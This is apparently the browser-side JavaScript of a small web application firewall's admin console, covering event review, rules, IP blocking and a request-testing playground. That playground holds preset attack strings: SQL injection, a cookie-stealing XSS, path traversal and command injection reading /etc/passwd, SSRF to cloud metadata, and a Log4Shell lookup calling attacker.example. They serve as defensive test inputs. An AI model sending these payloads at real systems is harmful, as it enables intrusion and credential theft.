/*
 * Mini WAF security console.
 *
 * Talks only to the WAF's admin API (same origin). All data is rendered with
 * DOM APIs (textContent), never innerHTML, so attack payloads shown in events
 * are displayed as inert text.
 */
'use strict';

const CATEGORIES = ['sqli', 'xss', 'traversal', 'lfi', 'rfi', 'cmdi', 'ssrf', 'smuggling', 'protocol', 'evasion',
  'scanner', 'xxe', 'policy', 'ratelimit', 'ipblock', 'infoleak', 'correlation', 'custom'];
const CATEGORY_LABELS = {
  sqli: 'SQL injection', xss: 'XSS', traversal: 'Path traversal', lfi: 'Local file incl.', rfi: 'Remote file incl.',
  cmdi: 'Command inj.', ssrf: 'SSRF', smuggling: 'Smuggling', protocol: 'Protocol', evasion: 'Evasion',
  scanner: 'Scanner', xxe: 'XXE', policy: 'Policy', ratelimit: 'Rate limit', ipblock: 'IP block',
  infoleak: 'Info leak', correlation: 'Correlation', custom: 'Custom',
};
const PAGE_SIZE = 25;

const state = {
  token: sessionStorage.getItem('miniwaf-token') || '',
  view: 'overview',
  timer: null,
  eventOffset: 0,
  eventTotal: 0,
  rules: [],
  config: null,
};

/* ------------------------------------------------------------------ DOM helpers */

const $ = (sel, root = document) => root.querySelector(sel);

function h(tag, attrs, ...children) {
  const el = document.createElement(tag);
  for (const [k, v] of Object.entries(attrs || {})) {
    if (v === null || v === undefined || v === false) continue;
    if (k === 'class') el.className = v;
    else if (k === 'text') el.textContent = v;
    else if (k.startsWith('on')) el.addEventListener(k.slice(2), v);
    else if (k === 'dataset') Object.assign(el.dataset, v);
    else el.setAttribute(k, v === true ? '' : v);
  }
  for (const c of children.flat()) {
    if (c === null || c === undefined || c === false) continue;
    el.appendChild(c instanceof Node ? c : document.createTextNode(String(c)));
  }
  return el;
}

function fill(el, ...children) {
  el.replaceChildren(...children.flat().filter((c) => c !== null && c !== undefined));
}

function emptyRow(cols, text) {
  return h('tr', {}, h('td', { colspan: cols, class: 'empty', text }));
}

const fmt = new Intl.NumberFormat();
const num = (n) => fmt.format(n || 0);

function timeAgo(ms) {
  const s = Math.max(0, Math.round((Date.now() - ms) / 1000));
  if (s < 60) return `${s}s ago`;
  if (s < 3600) return `${Math.floor(s / 60)}m ago`;
  if (s < 86400) return `${Math.floor(s / 3600)}h ago`;
  return new Date(ms).toLocaleString();
}

function clock(ms) {
  return new Date(ms).toLocaleTimeString();
}

function duration(s) {
  if (s < 60) return `${s}s`;
  if (s < 3600) return `${Math.floor(s / 60)}m ${s % 60}s`;
  const hrs = Math.floor(s / 3600);
  return hrs < 48 ? `${hrs}h ${Math.floor((s % 3600) / 60)}m` : `${Math.floor(hrs / 24)}d ${hrs % 24}h`;
}

function badge(text, cls) {
  return h('span', { class: `badge ${cls || text}`, text });
}

function toast(msg, isError = false) {
  const t = $('#toast');
  t.textContent = msg;
  t.className = `toast${isError ? ' error' : ''}`;
  clearTimeout(toast.timer);
  toast.timer = setTimeout(() => t.classList.add('hidden'), 3500);
}

/* ------------------------------------------------------------------ API */

class ApiError extends Error {
  constructor(status, message) {
    super(message);
    this.status = status;
  }
}

async function api(path, options = {}) {
  const opts = { method: options.method || 'GET', headers: { Authorization: `Bearer ${state.token}` } };
  if (options.body !== undefined) {
    opts.headers['Content-Type'] = 'application/json';
    opts.body = JSON.stringify(options.body);
  }
  const res = await fetch(path, opts);
  let data = null;
  try {
    data = await res.json();
  } catch (_) { /* empty body */ }
  if (res.status === 401) {
    showLogin('Session expired or token invalid.');
    throw new ApiError(401, 'authentication required');
  }
  if (!res.ok) throw new ApiError(res.status, (data && data.error) || `HTTP ${res.status}`);
  return data;
}

async function run(action, successMsg) {
  try {
    const r = await action();
    if (successMsg) toast(successMsg);
    return r;
  } catch (e) {
    if (e.status !== 401) toast(e.message, true);
    return undefined;
  }
}

/* ------------------------------------------------------------------ auth */

function showLogin(message) {
  stopTimer();
  $('#app').classList.add('hidden');
  $('#login').classList.remove('hidden');
  $('#login-error').textContent = message || '';
  $('#token-input').focus();
}

async function tryLogin(token) {
  state.token = token;
  try {
    await api('/api/stats');
    sessionStorage.setItem('miniwaf-token', token);
    $('#login').classList.add('hidden');
    $('#app').classList.remove('hidden');
    switchView(state.view);
    return true;
  } catch (e) {
    if (e.status !== 401) $('#login-error').textContent = `Cannot reach the WAF: ${e.message}`;
    return false;
  }
}

$('#login-form').addEventListener('submit', async (ev) => {
  ev.preventDefault();
  const token = $('#token-input').value.trim();
  if (!(await tryLogin(token))) $('#login-error').textContent ||= 'Invalid token.';
});

$('#logout').addEventListener('click', () => {
  sessionStorage.removeItem('miniwaf-token');
  state.token = '';
  showLogin('Signed out.');
});

/* ------------------------------------------------------------------ navigation */

const loaders = {
  overview: loadOverview,
  events: loadEvents,
  rules: loadRules,
  ip: loadIp,
  exclusions: loadExclusions,
  playground: () => {},
  settings: loadSettings,
};

function switchView(view) {
  state.view = view;
  document.querySelectorAll('.tab').forEach((t) => t.classList.toggle('active', t.dataset.view === view));
  document.querySelectorAll('.view').forEach((v) => v.classList.toggle('hidden', v.id !== `view-${view}`));
  refresh();
  restartTimer();
}

$('#tabs').addEventListener('click', (ev) => {
  const tab = ev.target.closest('.tab');
  if (tab) switchView(tab.dataset.view);
});
document.addEventListener('click', (ev) => {
  const go = ev.target.closest('[data-goto]');
  if (go) switchView(go.dataset.goto);
});

function refresh() {
  loadHeader();
  const loader = loaders[state.view];
  if (loader) loader();
}

function stopTimer() {
  clearInterval(state.timer);
  state.timer = null;
}

function restartTimer() {
  stopTimer();
  /* only views that show live data refresh automatically; forms are left alone */
  if ($('#auto-refresh').checked && ['overview', 'events', 'ip'].includes(state.view)) {
    state.timer = setInterval(refresh, 5000);
  }
}

$('#auto-refresh').addEventListener('change', restartTimer);
$('#refresh-now').addEventListener('click', refresh);

/* ------------------------------------------------------------------ header */

async function loadHeader() {
  try {
    const hres = await fetch('/api/health');
    const hd = await hres.json();
    const mode = $('#pill-mode');
    mode.textContent = `mode: ${hd.mode}`;
    mode.className = `pill ${hd.mode === 'block' ? 'ok' : hd.mode === 'detect' ? 'warn' : 'bad'}`;
    const up = $('#pill-upstream');
    up.textContent = `upstream ${hd.upstream.host}:${hd.upstream.port} ${hd.upstream.reachable ? 'up' : 'DOWN'}`;
    up.className = `pill ${hd.upstream.reachable ? 'ok' : 'bad'}`;
    $('#pill-uptime').textContent = `uptime ${duration(hd.uptime_s)}`;
    state.health = hd;
  } catch (_) {
    $('#pill-upstream').textContent = 'WAF unreachable';
    $('#pill-upstream').className = 'pill bad';
  }
}

/* ------------------------------------------------------------------ overview */

async function loadOverview() {
  const [stats, events] = await Promise.all([
    run(() => api('/api/stats')),
    run(() => api('/api/events?limit=8')),
  ]);
  if (!stats) return;
  renderKpis(stats);
  renderActivity(stats.timeline);
  renderCategories(stats.categories);
  renderTopIps(stats.top_attackers);
  renderTopRules(stats.top_rules);
  renderHealth(stats);
  if (events) renderRecent(events.events);
}

function renderKpis(s) {
  const pct = (n) => (s.total ? `${((n / s.total) * 100).toFixed(1)}% of traffic` : '—');
  const kpi = (label, value, sub, cls) => h('div', { class: `kpi ${cls || ''}` },
    h('div', { class: 'label', text: label }), h('div', { class: 'value', text: value }), h('div', { class: 'sub', text: sub }));
  fill($('#kpis'),
    kpi('Inspected', num(s.total), `${num(s.bytes_in)} bytes in`),
    kpi('Allowed', num(s.allowed), pct(s.allowed), 'allowed'),
    kpi('Blocked', num(s.blocked), pct(s.blocked), 'blocked'),
    kpi('Detected', num(s.detected), 'logged, not blocked', 'detected'),
    kpi('Rate limited', num(s.rate_limited), `${num(s.temp_blocks)} temp blocks active`),
    kpi('Avg latency', `${(s.avg_latency_ms || 0).toFixed(1)} ms`, `${num(s.upstream_errors)} upstream errors`));
}

function renderActivity(timeline) {
  const box = $('#chart-activity');
  const W = 720, H = 220, padL = 36, padB = 22, padT = 8;
  const max = Math.max(1, ...timeline.map((b) => b.total));
  const niceMax = Math.ceil(max / 5) * 5 || 5;
  const bw = (W - padL) / timeline.length;
  const svgNS = 'http://www.w3.org/2000/svg';
  const svg = document.createElementNS(svgNS, 'svg');
  svg.setAttribute('viewBox', `0 0 ${W} ${H}`);
  svg.setAttribute('preserveAspectRatio', 'none');
  const el = (name, attrs) => {
    const e = document.createElementNS(svgNS, name);
    for (const [k, v] of Object.entries(attrs)) e.setAttribute(k, v);
    return e;
  };
  const y = (v) => H - padB - (v / niceMax) * (H - padB - padT);
  for (let i = 0; i <= 4; i++) {
    const v = (niceMax / 4) * i;
    svg.appendChild(el('line', { x1: padL, x2: W, y1: y(v), y2: y(v), class: 'grid-line' }));
    const t = el('text', { x: padL - 6, y: y(v) + 3, 'text-anchor': 'end', class: 'axis' });
    t.textContent = Math.round(v);
    svg.appendChild(t);
  }
  const colors = { allowed: '#22c55e', detected: '#f59e0b', blocked: '#ef4444' };
  timeline.forEach((b, i) => {
    let base = 0;
    for (const key of ['allowed', 'detected', 'blocked']) {
      const v = b[key];
      if (!v) continue;
      const rect = el('rect', {
        x: padL + i * bw + 1, width: Math.max(1, bw - 2),
        y: y(base + v), height: Math.max(0.5, y(base) - y(base + v)), fill: colors[key], rx: 1,
      });
      const title = el('title', {});
      title.textContent = `${clock(b.t)} · ${key}: ${v} (total ${b.total})`;
      rect.appendChild(title);
      svg.appendChild(rect);
      base += v;
    }
    if (i % 10 === 0 || i === timeline.length - 1) {
      const t = el('text', { x: padL + i * bw + bw / 2, y: H - 6, 'text-anchor': 'middle', class: 'axis' });
      t.textContent = new Date(b.t).toLocaleTimeString([], { hour: '2-digit', minute: '2-digit' });
      svg.appendChild(t);
    }
  });
  fill(box, svg);
}

function renderCategories(cats) {
  /* IP blocks and rate limiting are enforcement outcomes, not attack classes (they have their own KPIs) */
  const attack = Object.entries(cats).filter(([k, v]) => v > 0 && k !== 'ipblock' && k !== 'ratelimit')
    .sort((a, b) => b[1] - a[1]);
  const box = $('#chart-categories');
  if (!attack.length) {
    fill(box, h('div', { class: 'empty', text: 'No attacks recorded yet.' }));
    return;
  }
  const max = attack[0][1];
  fill(box, attack.map(([k, v]) => {
    const fillEl = h('div', { class: 'bar-fill' });
    fillEl.style.width = `${Math.max(2, (v / max) * 100)}%`;
    return h('div', {
      class: 'bar-row', title: `Show ${CATEGORY_LABELS[k] || k} events`,
      onclick: () => openEventsWith({ category: k }),
    }, h('span', { text: CATEGORY_LABELS[k] || k }), h('div', { class: 'bar-track' }, fillEl),
    h('span', { class: 'bar-value', text: num(v) }));
  }));
}

function renderTopIps(list) {
  const body = $('#top-ips');
  if (!list.length) { fill(body, emptyRow(5, 'No attacking clients yet.')); return; }
  fill(body, list.map((c) => h('tr', {},
    h('td', { class: 'mono' }, h('button', { class: 'btn link', text: c.ip, onclick: () => openEventsWith({ ip: c.ip }) })),
    h('td', { text: num(c.blocked) }),
    h('td', { text: num(c.detected) }),
    h('td', {}, c.categories.map((x) => h('span', { class: 'tag', text: x }))),
    h('td', {}, h('button', { class: 'btn small danger', text: 'Block 1h', onclick: () => tempBlock(c.ip, 3600, 'blocked from top attackers') })))));
}

function renderTopRules(list) {
  const body = $('#top-rules');
  if (!list.length) { fill(body, emptyRow(3, 'No rule has fired yet.')); return; }
  fill(body, list.map((r) => h('tr', { class: 'clickable', onclick: () => openEventsWith({ q: String(r.id) }) },
    h('td', { class: 'mono', text: r.id }), h('td', { text: r.message }), h('td', { text: num(r.hits) }))));
}

function renderHealth(s) {
  const hd = state.health || { upstream: {} };
  const rows = [
    ['Mode', s.mode], ['Sensitivity', `${s.sensitivity} (block at score ≥ ${s.threshold})`],
    ['Upstream', `${hd.upstream.host}:${hd.upstream.port} · ${s.upstream_up ? 'reachable' : 'UNREACHABLE'} · ${hd.upstream.latency_ms ?? '?'} ms`],
    ['Rules', `${s.rules_enabled} enabled / ${s.rules_total}`],
    ['IP lists', `${s.denylist_size} denied · ${s.allowlist_size} allowed · ${s.temp_blocks} temporary`],
    ['Rate limiter', `${num(s.rate_limited_clients)} clients tracked`],
    ['Protocol errors', num(s.protocol_errors)], ['Response leaks', num(s.response_leaks)],
    ['Connections', `${hd.proxy ? hd.proxy.active_connections : '?'} active · ${hd.proxy ? hd.proxy.rejected_connections : '?'} rejected`],
    ['Uptime', duration(s.uptime_s)],
  ];
  fill($('#health'), rows.flatMap(([k, v]) => [h('dt', { text: k }), h('dd', { text: v })]));
}

function summarize(e) {
  if (e.matches.length) {
    const m = e.matches[0];
    return `${m.message}${m.reason ? ` — ${m.reason}` : ''}`;
  }
  return e.note || '';
}

function safeDecode(s) {
  /* for display only: show what the application received, still as plain text */
  try {
    return decodeURIComponent(s.replace(/\+/g, ' '));
  } catch (_) {
    return s;
  }
}

function requestLine(e) {
  return `${e.method || ''} ${safeDecode(e.path || '')}${e.query ? `?${safeDecode(e.query)}` : ''}`.trim();
}

function renderRecent(list) {
  const body = $('#recent-events');
  if (!list.length) { fill(body, emptyRow(5, 'No security events yet. Send some traffic through the WAF.')); return; }
  fill(body, list.map((e) => h('tr', { class: 'clickable', onclick: () => openEvent(e.id) },
    h('td', { text: timeAgo(e.ts_ms) }), h('td', {}, badge(e.action)), h('td', { class: 'mono', text: e.client_ip }),
    h('td', { class: 'cell-req', text: requestLine(e), title: requestLine(e) }), h('td', { class: 'cell-msg', text: summarize(e) }))));
}

/* ------------------------------------------------------------------ events */

function populateCategorySelects() {
  for (const sel of [$('#filter-category'), $('#rules-category'), $('#rule-form-category')]) {
    for (const c of CATEGORIES) sel.appendChild(h('option', { value: c, text: CATEGORY_LABELS[c] || c }));
  }
  $('#rule-form-category').value = 'custom';
}

function openEventsWith(filters) {
  const form = $('#event-filters');
  form.reset();
  for (const [k, v] of Object.entries(filters)) if (form.elements[k]) form.elements[k].value = v;
  state.eventOffset = 0;
  switchView('events');
}

async function loadEvents() {
  const form = $('#event-filters');
  const params = new URLSearchParams();
  for (const el of form.elements) if (el.name && el.value) params.set(el.name, el.value.trim());
  params.set('limit', PAGE_SIZE);
  params.set('offset', state.eventOffset);
  const data = await run(() => api(`/api/events?${params}`));
  if (!data) return;
  state.eventTotal = data.total;
  const body = $('#events-body');
  if (!data.events.length) fill(body, emptyRow(8, 'No events match these filters.'));
  else {
    fill(body, data.events.map((e) => h('tr', { class: 'clickable', onclick: () => openEvent(e.id) },
      h('td', { class: 'mono muted', text: e.id }),
      h('td', { text: clock(e.ts_ms), title: e.timestamp }),
      h('td', {}, badge(e.action), e.false_positive ? h('span', { class: 'tag', text: 'FP' }) : null),
      h('td', {}, badge(e.severity)),
      h('td', { class: 'mono', text: e.client_ip }),
      h('td', { class: 'cell-req', text: requestLine(e), title: requestLine(e) }),
      h('td', {}, e.categories.map((c) => h('span', { class: 'tag', text: c }))),
      h('td', { text: e.threshold ? `${e.anomaly_score}/${e.threshold}` : '—' }))));
  }
  const from = data.total ? state.eventOffset + 1 : 0;
  $('#events-page').textContent = `${from}–${state.eventOffset + data.events.length} of ${num(data.total)}`;
  $('#events-prev').disabled = state.eventOffset === 0;
  $('#events-next').disabled = state.eventOffset + PAGE_SIZE >= data.total;
}

$('#event-filters').addEventListener('submit', (ev) => {
  ev.preventDefault();
  state.eventOffset = 0;
  loadEvents();
});
$('#filters-reset').addEventListener('click', () => {
  $('#event-filters').reset();
  state.eventOffset = 0;
  loadEvents();
});
$('#events-prev').addEventListener('click', () => {
  state.eventOffset = Math.max(0, state.eventOffset - PAGE_SIZE);
  loadEvents();
});
$('#events-next').addEventListener('click', () => {
  if (state.eventOffset + PAGE_SIZE < state.eventTotal) state.eventOffset += PAGE_SIZE;
  loadEvents();
});

async function openEvent(id) {
  const e = await run(() => api(`/api/events/${id}`));
  if (!e) return;
  $('#drawer-title').textContent = `Event #${e.id}`;
  const kv = (rows) => h('dl', { class: 'kv' }, rows.flatMap(([k, v]) => [h('dt', { text: k }), h('dd', {}, v)]));
  const matches = e.matches.length
    ? h('table', { class: 'table compact' },
      h('thead', {}, h('tr', {}, ['Rule', 'Severity', 'Location', 'Reason', 'Evidence'].map((t) => h('th', { text: t })))),
      h('tbody', {}, e.matches.map((m) => h('tr', {},
        h('td', {}, h('div', { class: 'mono', text: m.rule_id || '—' }), h('div', { class: 'small muted', text: m.message })),
        h('td', {}, badge(m.severity), h('div', { class: 'small muted', text: `${m.category} · ${m.action}` })),
        h('td', { class: 'mono small', text: m.location }),
        h('td', { text: m.reason }),
        h('td', {}, m.evidence ? h('div', { class: 'evidence', text: m.evidence }) : '—')))))
    : h('div', { class: 'empty', text: 'No rule matches recorded.' });

  const scopeSel = h('select', {},
    h('option', { value: 'path', text: `this path (${e.path})` }),
    h('option', { value: 'parameter', text: 'this path + parameter' }),
    h('option', { value: 'rule', text: 'whole site (disable rule everywhere)' }));
  const canExclude = e.matches.some((m) => m.rule_id > 0);

  fill($('#drawer-body'),
    h('div', { class: 'verdict' }, h('span', { class: `big ${e.action}`, text: e.action }), badge(e.severity),
      h('span', { class: 'muted', text: e.threshold ? `score ${e.anomaly_score} / threshold ${e.threshold}` : e.source })),
    kv([
      ['Time', `${e.timestamp} (${timeAgo(e.ts_ms)})`], ['Request ID', h('code', { text: e.request_id })],
      ['Client', h('code', { text: e.client_ip })], ['Source', e.source],
      ['Request', h('code', { text: requestLine(e) })], ['Host', e.host || '—'],
      ['User-Agent', e.user_agent || '—'], ['Status', `${e.status || '—'}${e.upstream_status ? ` (upstream ${e.upstream_status})` : ''}`],
      ['Categories', e.categories.join(', ') || '—'], ['Duration', `${e.duration_ms} ms`],
      ['Note', e.note || '—'], ['False positive', e.false_positive ? 'yes' : 'no'],
    ]),
    h('div', { class: 'section-title', text: 'Detections' }), matches,
    h('div', { class: 'section-title', text: 'Response actions' }),
    h('div', { class: 'actions' },
      canExclude && !e.false_positive ? [
        scopeSel,
        h('button', {
          class: 'btn', text: 'Mark as false positive',
          onclick: async () => {
            const r = await run(() => api(`/api/events/${e.id}/false-positive`, { method: 'POST', body: { scope: scopeSel.value } }),
              'Exclusion created; matching requests will no longer trigger these rules.');
            if (r) openEvent(e.id);
          },
        }),
      ] : null,
      h('button', { class: 'btn danger', text: 'Block IP for 1 hour', onclick: () => tempBlock(e.client_ip, 3600, `from event ${e.id}`) }),
      h('button', {
        class: 'btn danger', text: 'Add IP to denylist',
        onclick: () => run(() => api('/api/ip', { method: 'POST', body: { list: 'deny', cidr: e.client_ip, note: `from event ${e.id}` } }),
          `${e.client_ip} added to the denylist`),
      }),
      h('button', { class: 'btn ghost', text: 'All events from this IP', onclick: () => { closeDrawer(); openEventsWith({ ip: e.client_ip }); } })));
  $('#drawer').classList.remove('hidden');
  $('#drawer').setAttribute('aria-hidden', 'false');
}

function closeDrawer() {
  $('#drawer').classList.add('hidden');
  $('#drawer').setAttribute('aria-hidden', 'true');
}
$('#drawer-close').addEventListener('click', closeDrawer);
document.addEventListener('keydown', (ev) => { if (ev.key === 'Escape') closeDrawer(); });

async function tempBlock(ip, seconds, reason) {
  await run(() => api('/api/ip/temp', { method: 'POST', body: { ip, seconds, reason } }), `${ip} blocked for ${duration(seconds)}`);
  if (state.view === 'ip') loadIp();
}

/* ------------------------------------------------------------------ rules */

async function loadRules() {
  const data = await run(() => api('/api/rules'));
  if (!data) return;
  state.rules = data.rules;
  renderRules();
}

function renderRules() {
  const cat = $('#rules-category').value;
  const st = $('#rules-state').value;
  const q = $('#rules-search').value.trim().toLowerCase();
  const list = state.rules.filter((r) => (!cat || r.category === cat)
    && (!st || (st === 'on' && r.enabled) || (st === 'off' && !r.enabled) || (st === 'custom' && r.custom))
    && (!q || String(r.id).includes(q) || r.message.toLowerCase().includes(q) || r.argument.toLowerCase().includes(q)));
  const body = $('#rules-body');
  if (!list.length) { fill(body, emptyRow(11, 'No rules match.')); return; }
  fill(body, list.map((r) => {
    const toggle = h('input', { type: 'checkbox', class: 'toggle', checked: r.enabled, title: r.enabled ? 'Disable rule' : 'Enable rule' });
    toggle.addEventListener('change', async () => {
      const ok = await run(() => api(`/api/rules/${r.id}`, { method: 'PATCH', body: { enabled: toggle.checked } }),
        `Rule ${r.id} ${toggle.checked ? 'enabled' : 'disabled'}`);
      if (ok) { r.enabled = toggle.checked; renderRules(); } else toggle.checked = !toggle.checked;
    });
    return h('tr', { class: r.enabled ? '' : 'disabled' },
      h('td', {}, toggle), h('td', { class: 'mono', text: r.id }), h('td', { text: r.category }),
      h('td', {}, badge(r.severity === 'auto' ? 'auto' : r.severity, r.severity === 'auto' ? 'none' : r.severity)),
      h('td', { text: r.level }), h('td', { text: r.action }), h('td', { class: 'mono small', text: r.targets }),
      h('td', { class: 'small', title: r.argument }, h('div', { text: r.operator }), h('div', { class: 'mono muted cell-req', text: r.argument })),
      h('td', { text: r.message }), h('td', { text: num(r.hits) }),
      h('td', {}, r.custom ? h('button', {
        class: 'btn small danger', text: 'Delete',
        onclick: async () => {
          if (!confirm(`Delete custom rule ${r.id}?`)) return;
          if (await run(() => api(`/api/rules/${r.id}`, { method: 'DELETE' }), `Rule ${r.id} deleted`)) loadRules();
        },
      }) : null));
  }));
}

['#rules-category', '#rules-state'].forEach((s) => $(s).addEventListener('change', renderRules));
$('#rules-search').addEventListener('input', renderRules);
$('#rule-new-toggle').addEventListener('click', () => $('#rule-form').classList.toggle('hidden'));
$('#rule-form-cancel').addEventListener('click', () => $('#rule-form').classList.add('hidden'));
$('#rule-form').addEventListener('submit', async (ev) => {
  ev.preventDefault();
  const f = ev.target.elements;
  const body = {
    category: f.category.value, severity: f.severity.value, level: Number(f.level.value), action: f.action.value,
    operator: f.operator.value, targets: f.targets.value.trim(), argument: f.argument.value, message: f.message.value.trim(),
  };
  const r = await run(() => api('/api/rules', { method: 'POST', body }), 'Custom rule created');
  if (r) {
    ev.target.reset();
    ev.target.classList.add('hidden');
    $('#rule-form-category').value = 'custom';
    loadRules();
  }
});

/* ------------------------------------------------------------------ IP access */

async function loadIp() {
  const data = await run(() => api('/api/ip'));
  if (!data) return;
  const row = (list, e, label) => h('tr', {},
    h('td', { class: 'mono', text: e.cidr }), h('td', { text: e.note || '—' }),
    h('td', { text: list === 'temp' ? `in ${duration(e.remaining_s)}` : num(e.hits) }),
    h('td', {}, h('button', {
      class: 'btn small', text: label,
      onclick: async () => {
        const q = new URLSearchParams({ list, cidr: e.cidr });
        if (await run(() => api(`/api/ip?${q}`, { method: 'DELETE' }), `${e.cidr} removed`)) loadIp();
      },
    })));
  fill($('#ip-deny'), data.deny.length ? data.deny.map((e) => row('deny', e, 'Remove')) : emptyRow(4, 'Empty'));
  fill($('#ip-allow'), data.allow.length ? data.allow.map((e) => row('allow', e, 'Remove')) : emptyRow(4, 'Empty'));
  fill($('#ip-temp'), data.temp.length ? data.temp.map((e) => row('temp', e, 'Unblock')) : emptyRow(4, 'No active temporary blocks'));
}

$('#ip-form').addEventListener('submit', async (ev) => {
  ev.preventDefault();
  const f = ev.target.elements;
  const ok = await run(() => api('/api/ip', { method: 'POST', body: { list: f.list.value, cidr: f.cidr.value.trim(), note: f.note.value.trim() } }),
    `${f.cidr.value.trim()} added to the ${f.list.value}list`);
  if (ok) { f.cidr.value = ''; f.note.value = ''; loadIp(); }
});

$('#temp-form').addEventListener('submit', async (ev) => {
  ev.preventDefault();
  const f = ev.target.elements;
  await tempBlock(f.ip.value.trim(), Number(f.seconds.value), f.reason.value.trim() || 'manual block from dashboard');
  f.ip.value = '';
  loadIp();
});

/* ------------------------------------------------------------------ exclusions */

async function loadExclusions() {
  const data = await run(() => api('/api/exclusions'));
  if (!data) return;
  const body = $('#excl-body');
  if (!data.exclusions.length) { fill(body, emptyRow(7, 'No exclusions. All rules apply everywhere.')); return; }
  fill(body, data.exclusions.map((x) => h('tr', {},
    h('td', { class: 'mono', text: x.id }), h('td', { class: 'mono', text: x.rule_id || 'all rules' }),
    h('td', { class: 'mono', text: x.path_prefix || '(any path)' }), h('td', { class: 'mono', text: x.param || '(any)' }),
    h('td', { text: x.note || '—' }), h('td', { text: timeAgo(x.created_ms) }),
    h('td', {}, h('button', {
      class: 'btn small danger', text: 'Remove',
      onclick: async () => { if (await run(() => api(`/api/exclusions/${x.id}`, { method: 'DELETE' }), 'Exclusion removed')) loadExclusions(); },
    })))));
}

$('#excl-form').addEventListener('submit', async (ev) => {
  ev.preventDefault();
  const f = ev.target.elements;
  const body = { rule_id: Number(f.rule_id.value || 0), path_prefix: f.path_prefix.value.trim(), param: f.param.value.trim(), note: f.note.value.trim() };
  if (await run(() => api('/api/exclusions', { method: 'POST', body }), 'Exclusion added')) { ev.target.reset(); loadExclusions(); }
});

/* ------------------------------------------------------------------ playground */

const PRESETS = {
  'Normal search': { method: 'GET', path: '/search?q=waterproof+boots&page=2', headers: 'User-Agent: Mozilla/5.0', body: '' },
  'SQL injection': { method: 'GET', path: "/products?id=1' UNION SELECT username,password FROM users--", headers: 'User-Agent: Mozilla/5.0', body: '' },
  'XSS (JSON body)': { method: 'POST', path: '/api/comments', headers: 'Content-Type: application/json\nUser-Agent: Mozilla/5.0', body: '{"author":"eve","text":"<img src=x onerror=alert(document.cookie)>"}' },
  'Path traversal': { method: 'GET', path: '/files?name=..%2f..%2f..%2fetc%2fpasswd', headers: 'User-Agent: Mozilla/5.0', body: '' },
  'Command injection': { method: 'POST', path: '/tools/ping', headers: 'Content-Type: application/x-www-form-urlencoded\nUser-Agent: Mozilla/5.0', body: 'host=127.0.0.1;cat /etc/passwd' },
  'SSRF': { method: 'GET', path: '/fetch?url=http://169.254.169.254/latest/meta-data/', headers: 'User-Agent: Mozilla/5.0', body: '' },
  'Log4Shell': { method: 'GET', path: '/', headers: 'User-Agent: ${jndi:ldap://attacker.example/a}', body: '' },
  'Scanner UA': { method: 'GET', path: '/admin', headers: 'User-Agent: sqlmap/1.7.2#stable (https://sqlmap.org)', body: '' },
};

function initPresets() {
  const box = $('#pg-presets');
  for (const [name, p] of Object.entries(PRESETS)) {
    box.appendChild(h('button', {
      type: 'button', class: 'btn small', text: name,
      onclick: () => {
        const f = $('#pg-form').elements;
        f.method.value = p.method; f.path.value = p.path; f.headers.value = p.headers; f.body.value = p.body;
      },
    }));
  }
}

function encodePath(raw) {
  /* keep already-encoded sequences, encode characters a real client would */
  return raw.replace(/[^A-Za-z0-9\-._~:/?#[\]@!$&'()*+,;=%]/g, (c) => encodeURIComponent(c)).replace(/'/g, '%27');
}

$('#pg-form').addEventListener('submit', async (ev) => {
  ev.preventDefault();
  const f = ev.target.elements;
  const headers = {};
  for (const line of f.headers.value.split('\n')) {
    const i = line.indexOf(':');
    if (i > 0) headers[line.slice(0, i).trim()] = line.slice(i + 1).trim();
  }
  const body = { method: f.method.value, path: encodePath(f.path.value.trim() || '/'), headers, body: f.body.value };
  const r = await run(() => api('/api/test', { method: 'POST', body }));
  if (!r) return;
  const pct = Math.min(100, (r.anomaly_score / Math.max(1, r.threshold)) * 100);
  const bar = h('div', {});
  bar.style.width = `${pct}%`;
  fill($('#pg-result'),
    h('div', { class: 'verdict' }, h('span', { class: `big ${r.verdict}`, text: r.verdict }),
      r.status ? h('span', { class: 'muted', text: `HTTP ${r.status}` }) : null, badge(r.severity)),
    h('div', { class: 'verdict' }, h('span', { class: 'muted', text: `Anomaly score ${r.anomaly_score} / ${r.threshold}` }),
      h('div', { class: 'scorebar' }, bar)),
    h('p', { class: 'muted small', text: `${r.values_inspected} values inspected · canonical path ${r.canonical_path}${r.denied ? ' · a deny rule matched' : ''}` }),
    r.matches.length ? h('table', { class: 'table compact' },
      h('thead', {}, h('tr', {}, ['Rule', 'Severity', 'Location', 'Reason', 'Evidence'].map((t) => h('th', { text: t })))),
      h('tbody', {}, r.matches.map((m) => h('tr', {},
        h('td', {}, h('div', { class: 'mono', text: m.rule_id }), h('div', { class: 'small muted', text: m.message })),
        h('td', {}, badge(m.severity), h('div', { class: 'small muted', text: `${m.action} · conf ${m.confidence}` })),
        h('td', { class: 'mono small', text: m.location }), h('td', { text: m.reason }),
        h('td', {}, m.evidence ? h('div', { class: 'evidence', text: m.evidence }) : '—')))))
      : h('div', { class: 'empty', text: 'No rule matched — this request would be allowed.' }));
});

/* ------------------------------------------------------------------ settings */

const BOOL_SETTINGS = ['rate_limit_enabled', 'correlation_enabled', 'response_inspection', 'security_headers', 'strip_server_headers', 'log_allowed'];

async function loadSettings() {
  const c = await run(() => api('/api/config'));
  if (!c) return;
  state.config = c;
  const f = $('#settings-form').elements;
  for (const el of f) {
    if (!el.name || !(el.name in c)) continue;
    if (el.type === 'checkbox') el.checked = !!c[el.name];
    else el.value = c[el.name];
  }
  const st = c.static;
  fill($('#static-config'), [
    ['Listen', `${st.listen}:${st.listen_port}${st.tls ? ' (TLS)' : ''}`], ['Upstream', `${st.upstream_host}:${st.upstream_port}`],
    ['Workers', st.workers], ['Rules file', st.rules_file], ['Event log', st.event_log],
    ['Max URI length', num(st.max_uri_length)], ['Max header bytes', num(st.max_header_bytes)],
    ['Effective threshold', c.effective_threshold],
  ].flatMap(([k, v]) => [h('dt', { text: k }), h('dd', { text: String(v) })]));
}

$('#settings-form').addEventListener('submit', async (ev) => {
  ev.preventDefault();
  const f = ev.target.elements;
  const changes = {};
  for (const el of f) {
    if (!el.name || !state.config || !(el.name in state.config)) continue;
    let v;
    if (BOOL_SETTINGS.includes(el.name)) v = el.checked;
    else if (el.type === 'number') v = Number(el.value);
    else v = el.value;
    if (String(v) !== String(state.config[el.name])) changes[el.name] = v;
  }
  if (!Object.keys(changes).length) { toast('Nothing to save'); return; }
  const r = await run(() => api('/api/config', { method: 'PATCH', body: changes }), `Saved: ${Object.keys(changes).join(', ')}`);
  if (r) { loadSettings(); loadHeader(); }
});
$('#settings-reload').addEventListener('click', () => { loadSettings(); toast('Changes discarded'); });
$('#stats-reset').addEventListener('click', async () => {
  if (!confirm('Reset all counters, charts and top-attacker statistics?')) return;
